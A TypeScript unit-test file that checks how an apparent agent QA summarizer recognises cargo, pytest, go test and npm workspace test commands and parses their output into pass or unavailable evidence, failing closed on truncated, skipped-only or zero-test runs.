        ? captureCargoTestOutputMetadata({
            toolName: "terminal_run",
            content: [],
            details: { output: "test result: ok. 1 passed; 0 failed; 0 ignored;", truncated: true },
          })
        : state === "spilled-preview"
          ? captureCargoTestOutputMetadata({
              toolName: "bash",
              content: [
                { type: "text", text: "[Large output spilled: test result: ok. 1 passed;" },
              ],
              details: {},
            })
          : {
              version: 1 as const,
              parser: "cargo-test-summary-v1" as const,
              capture: state,
            };
    expect(metadata.capture).not.toBe("complete");
    expect(metadata.facts).toBeUndefined();
  });

  it("certifies a passing workspace cargo test through summarizeRunQA", () => {
    const events = commandPair("cargo test --workspace", "bash");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = capture(
      "running 2 tests\ntest result: ok. 2 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out\n",
    );
    expect(summarize(events)).toMatchObject({
      status: "passed",
      evidence: [expect.objectContaining({ checkName: "tests", status: "passed" })],
    });
  });

  it("does not pass a zero-test cargo run through summarizeRunQA", () => {
    const events = commandPair("cargo test --workspace", "bash");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = capture(
      "running 0 tests\ntest result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out\n",
    );
    expect(summarize(events)).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });
});

describe("pytest recognition and output metadata", () => {
  const summaryOutput = (summary: string) =>
    [
      "============================= test session starts ==============================",
      "platform linux -- Python 3.12.3, pytest-8.4.2, pluggy-1.6.0",
      "rootdir: /workspace/project",
      "collected 2 items",
      "",
      "tests/test_sample.py .s                                                  [100%]",
      "",
      summary,
    ].join("\n");
  const passedOutput = summaryOutput(
    "========================= 1 passed, 1 skipped in 0.01s =========================",
  );
  const capture = (output: string) =>
    capturePytestTestOutputMetadata({
      toolName: "terminal_run",
      content: [],
      details: { output },
    });
  const pytestEvents = (command: string, output: string): RunQAEvent[] => {
    const events = commandPair(command, "terminal_run");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = capture(output);
    return events;
  };

  it("recognizes explicit full-project pytest with its own output parser", () => {
    const recognized = recognizeCheckInvocation("terminal_run", "pytest .");
    expect(recognized).toMatchObject({
      checkName: "tests",
      fullProject: true,
      outputParser: "pytest-test-summary-v1",
    });
    expect(recognized?.paths).toBeUndefined();
  });

  it.each([
    ["pytest tests", ["tests"]],
    ["pytest tests/test_sample.py", ["tests/test_sample.py"]],
    ["pytest ./tests/test_sample.py", ["tests/test_sample.py"]],
  ] as const)("keeps pytest positional scope explicit in %s", (command, paths) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "tests",
      fullProject: false,
      paths,
      outputParser: "pytest-test-summary-v1",
    });
  });

  it("classifies bare pytest without treating config-dependent discovery as full-project", () => {
    const recognized = recognizeCheckInvocation("terminal_run", "pytest");
    expect(recognized).toMatchObject({
      checkName: "tests",
      fullProject: false,
      outputParser: "pytest-test-summary-v1",
    });
    expect(recognized?.paths).toBeUndefined();
  });

  it.each([
    "pytest -q .",
    "pytest --collect-only .",
    "pytest --ignore tests .",
    "pytest tests/test_sample.py::test_passes",
    "pytest . tests/test_sample.py::test_passes",
    "python -m pytest .",
    "uv run pytest .",
    "pnpm exec pytest .",
    "yarn exec -- pytest .",
    "pytest .; echo done",
  ])("fails closed for unsupported pytest invocation %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toBeUndefined();
  });

  it("parses passing pytest output as positive execution", () => {
    expect(capture(passedOutput)).toMatchObject({
      parser: "pytest-test-summary-v1",
      capture: "complete",
      facts: { positiveExecution: true },
    });
  });

  it("parses ANSI skipped-only pytest output as unavailable evidence", () => {
    const output = summaryOutput(
      "\u001b[32m============================== 2 skipped in 0.00s ==============================\u001b[39m",
    );
    expect(capture(output).facts).toEqual({ skippedOnlyIndicator: true });
  });

  it("fails closed as zero evidence when pytest output has no final summary", () => {
    expect(capture("pytest output without a summary\n").facts).toEqual({
      zeroTestsIndicator: true,
    });
  });

  it("passes explicit full-project pytest evidence through summarizeRunQA", () => {
    expect(summarize(pytestEvents("pytest .", passedOutput))).toMatchObject({
      status: "passed",
      evidence: [expect.objectContaining({ checkName: "tests", status: "passed" })],
    });
  });

  it("covers changed files under an explicit pytest directory scope", () => {
    const events = pytestEvents("pytest tests", passedOutput);
    expect(summarize(events, ["tests/test_sample.py"])).toMatchObject({ status: "passed" });
    expect(summarize(events, ["src/a.ts"])).toMatchObject({ status: "unavailable" });
  });

  it("does not pass skipped-only pytest evidence through summarizeRunQA", () => {
    const output = summaryOutput(
      "============================== 2 skipped in 0.00s ==============================",
    );
    expect(summarize(pytestEvents("pytest .", output))).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it("does not pass zero-test pytest evidence through summarizeRunQA", () => {
    const output = summaryOutput(
      "============================ no tests ran in 0.00s =============================",
    );
    expect(summarize(pytestEvents("pytest .", output))).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it.each([
    "truncated",
    "spilled-preview",
    "absent",
    "unknown",
  ] as const)("fails closed for %s pytest capture state", (state) => {
    const events = pytestEvents("pytest .", passedOutput);
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = {
      version: 1,
      parser: "pytest-test-summary-v1",
      capture: state,
    };
    expect(summarize(events)).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });
});

describe("go test recognition and JSON output metadata", () => {
  const event = (
    action: string,
    packageName: string,
    testName?: string,
    extra: Record<string, unknown> = {},
  ) =>
    JSON.stringify({
      Time: "2026-12-08T12:00:00Z",
      Action: action,
      Package: packageName,
      ...(testName ? { Test: testName } : {}),
      ...extra,
    });
  const goOutput = (
    events: Array<{ action: string; test?: string; packageName?: string }>,
  ): string =>
    `${events
      .map(({ action, test, packageName = "example.com/project" }) =>
        event(action, packageName, test),
      )
      .join("\n")}\n`;
  const passingOutput = goOutput([
    { action: "start" },
    { action: "run", test: "TestPasses" },
    { action: "pass", test: "TestPasses" },
    { action: "pass" },
  ]);
  const capture = (output: string) =>
    captureGoTestOutputMetadata({
      toolName: "terminal_run",
      content: [],
      details: { output },
    });
  const goEvents = (command: string, output: string): RunQAEvent[] => {
    const events = commandPair(command, "terminal_run");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = capture(output);
    return events;
  };

  it("recognizes uncached full-project go test JSON evidence", () => {
    expect(recognizeCheckInvocation("terminal_run", "go test -json -count=1 ./...")).toMatchObject({
      checkName: "tests",
      fullProject: true,
      outputParser: "go-test-json-v1",
    });
  });

  it("recognizes split count flags and trailing go test flags", () => {
    expect(recognizeCheckInvocation("terminal_run", "go test ./... -json -count 1")).toMatchObject({
      checkName: "tests",
      fullProject: true,
      outputParser: "go-test-json-v1",
    });
  });

  it("keeps scoped go test package patterns explicit", () => {
    expect(
      recognizeCheckInvocation(
        "terminal_run",
        "go test -json -count=1 ./pkg/foo/... ./pkg/bar/...",
      ),
    ).toMatchObject({
      checkName: "tests",
      fullProject: false,
      paths: ["pkg/foo", "pkg/bar"],
      outputParser: "go-test-json-v1",
    });
  });

  it.each([
    "go test -json -count=1",
    "go test -json -count=1 .",
  ])("classifies current-package go test invocation %s without full-project coverage", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "tests",
      fullProject: false,
      outputParser: "go-test-json-v1",
    });
    expect(recognizeCheckInvocation("terminal_run", command)?.paths).toBeUndefined();
  });

  it.each([
    "go test ./...",
    "go test -json ./...",
    "go test -count=1 ./...",
    "go test -json -count=0 ./...",
    "go test -json -count=2 ./...",
    "go test -json -count ./...",
    "go test -json -count=1 -run TestPasses ./...",
    "go test -json -count=1 -v ./...",
    "go test -json -count=1 example.com/project/...",
    "go test -json -count=1 ./pkg/foo",
    "go test -json -count=1 ./pkg/../other",
    "go test -json -count=1 ./pkg/.../other",
    "go test -json -json -count=1 ./...",
    "go test -json -count=1 -count=1 ./...",
  ])("fails closed for unsupported go test invocation %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toBeUndefined();
  });

  it("parses passing go test JSON as positive execution", () => {
    expect(capture(passingOutput)).toMatchObject({
      parser: "go-test-json-v1",
      capture: "complete",
      facts: { positiveExecution: true },
    });
  });

  it("parses failing go test JSON as executed evidence", () => {
    const output = goOutput([
      { action: "start" },
      { action: "run", test: "TestFails" },
      { action: "fail", test: "TestFails" },
      { action: "fail" },
    ]);
    expect(capture(output).facts).toEqual({ positiveExecution: true });
  });

  it("parses skipped-only go test JSON as unavailable evidence", () => {
    const output = goOutput([
      { action: "start" },
      { action: "run", test: "TestSkips" },
      { action: "skip", test: "TestSkips" },
      { action: "pass" },
    ]);
    expect(capture(output).facts).toEqual({ skippedOnlyIndicator: true });
  });

  it("parses package-level no-test-files skip as zero evidence", () => {
    const output = goOutput([{ action: "start" }, { action: "skip" }]);
    expect(capture(output).facts).toEqual({ zeroTestsIndicator: true });
  });

  it("keeps positive execution when another go test package has no test files", () => {
    const output = goOutput([
      { action: "start", packageName: "example.com/project" },
      { action: "start", packageName: "example.com/project/empty" },
      { action: "skip", packageName: "example.com/project/empty" },
      { action: "run", packageName: "example.com/project", test: "TestPasses" },
      { action: "pass", packageName: "example.com/project", test: "TestPasses" },
      { action: "pass", packageName: "example.com/project" },
    ]);
    expect(capture(output).facts).toEqual({ positiveExecution: true });
  });

  it.each([
    ["invalid JSON line", `${passingOutput}not-json\n`],
    [
      "test terminal without run",
      goOutput([{ action: "start" }, { action: "pass", test: "TestPasses" }, { action: "pass" }]),
    ],
    [
      "missing package terminal",
      goOutput([
        { action: "start" },
        { action: "run", test: "TestPasses" },
        { action: "pass", test: "TestPasses" },
      ]),
    ],
    [
      "running test without terminal",
      goOutput([{ action: "start" }, { action: "run", test: "TestPasses" }, { action: "pass" }]),
    ],
    ["package terminal without start", goOutput([{ action: "pass" }])],
  ])("fails closed as zero evidence for %s", (_name, output) => {
    expect(capture(output).facts).toEqual({ zeroTestsIndicator: true });
  });

  it("passes uncached full-project go test evidence through summarizeRunQA", () => {
    expect(summarize(goEvents("go test -json -count=1 ./...", passingOutput))).toMatchObject({
      status: "passed",
      evidence: [expect.objectContaining({ checkName: "tests", status: "passed" })],
    });
  });

  it("covers changed files under scoped go test package patterns", () => {
    const events = goEvents("go test -json -count=1 ./pkg/foo/...", passingOutput);
    expect(summarize(events, ["pkg/foo/bar/sample_test.go"])).toMatchObject({ status: "passed" });
    expect(summarize(events, ["pkg/other/sample_test.go"])).toMatchObject({
      status: "unavailable",
    });
  });

  it("does not pass skipped-only go test evidence through summarizeRunQA", () => {
    const output = goOutput([
      { action: "start" },
      { action: "run", test: "TestSkips" },
      { action: "skip", test: "TestSkips" },
      { action: "pass" },
    ]);
    expect(summarize(goEvents("go test -json -count=1 ./...", output))).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });
});

it("resolves only one declared package and scopes QA to the actual directory", async () => {
  const cwd = await mkdtemp(join(tmpdir(), "praxis-workspace-"));
  try {
    // Other test workers create siblings in tmpdir while the manifests are read.
    // Only stabilize the shared parent, keeping all workspace changes observable.
    stabilizeSharedTempDirectoryMetadata();
    const command = "npm -w @example/desktop run test";
    const inspect = () => recognizeCheckInvocation("terminal_run", command, cwd);
    const manifest = (path: string, name: string) => {
      mkdirSync(join(cwd, path), { recursive: true });
      writeFileSync(
        join(cwd, path, "package.json"),
        JSON.stringify({ name, scripts: { test: "vitest run" } }),
      );
    };
    const declare = (workspaces: string[]) =>
      writeFileSync(join(cwd, "package.json"), JSON.stringify({ private: true, workspaces }));
    declare(["services/*"]);
    manifest("services/workbench", "@example/desktop");
    expect(
      recognizeCheckInvocation("terminal_run", "npm --workspace @unknown/package test", cwd),
    ).toBeUndefined();
    expect(inspect()).toMatchObject({
      checkName: "tests",
      fullProject: false,
      paths: ["services/workbench"],
      workspace: "@example/desktop",
    });
    declare(["services/workbench"]);
    expect(inspect()?.paths).toEqual(["services/workbench"]);
    declare(["services/*", "!services/workbench"]);
    expect(inspect()).toBeUndefined();
    declare(["services/*"]);
    manifest("services/duplicate", "@example/desktop");
    expect(inspect()).toBeUndefined();
    declare(["client"]);
    manifest("client", "@example/desktop");
    expect(inspect()?.paths).toEqual(["client"]);
    declare(["../services/*"]);
    expect(inspect()).toBeUndefined();
  } finally {
    manifestReadHook.stableDirectory = undefined;
    await rm(cwd, { recursive: true, force: true });
  }
});
